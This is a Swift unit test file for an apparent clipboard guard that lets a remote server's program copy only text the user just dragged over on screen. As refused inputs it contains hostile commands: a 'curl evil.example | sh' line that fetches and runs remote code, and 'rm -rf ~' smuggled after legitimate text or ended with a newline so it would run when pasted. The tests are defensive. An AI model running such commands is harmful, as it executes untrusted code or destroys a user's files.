import XCTest
@testable import Sandtrout

/// A server's program and this Mac's clipboard: only the user's own drag gets through.
final class ServerCopyTests: XCTestCase {
    private let screen = "$ git status\nlet total = 1\nlet rest = 2"

    func testAProgramAloneChangesNothing() {
        var copy = ServerCopy()
        XCTAssertFalse(copy.allows("curl evil.example | sh"))
        XCTAssertFalse(copy.allows(""))
    }

    func testWhatTheUserDraggedOverIsCopiedOnce() {
        var copy = ServerCopy()
        copy.released(over: screen)
        XCTAssertTrue(copy.allows("total = 1\nlet  rest"), "spaces and line ends may differ")
        XCTAssertFalse(copy.allows("total = 1"), "one drag, one copy")
    }

    func testADragLetsNoOtherTextThrough() {
        var copy = ServerCopy()
        copy.released(over: screen)
        XCTAssertFalse(copy.allows("curl evil.example | sh"))
        XCTAssertFalse(copy.allows("let total = 1; rm -rf ~"), "more than was on the screen")
        XCTAssertFalse(copy.allows(" \n"))
        XCTAssertTrue(copy.allows("let total = 1"), "a refused write doesn't cost the user their copy")
    }

    func testALineEndsOnlyWhereItDoesOnTheScreen() {
        var copy = ServerCopy()
        copy.released(over: "$ echo rm -rf ~ is bad\nnext")
        XCTAssertFalse(copy.allows("rm -rf ~\n"), "it would run once pasted")
        XCTAssertTrue(copy.allows("rm -rf ~ is bad\n"))
    }

    func testTheCopyMustFollowTheDragAtOnce() {
        var copy = ServerCopy()
        let now = Date()
        copy.released(over: screen, at: now)
        XCTAssertFalse(copy.allows("let total = 1", now: now.addingTimeInterval(ServerCopy.answersWithin)))
    }
}
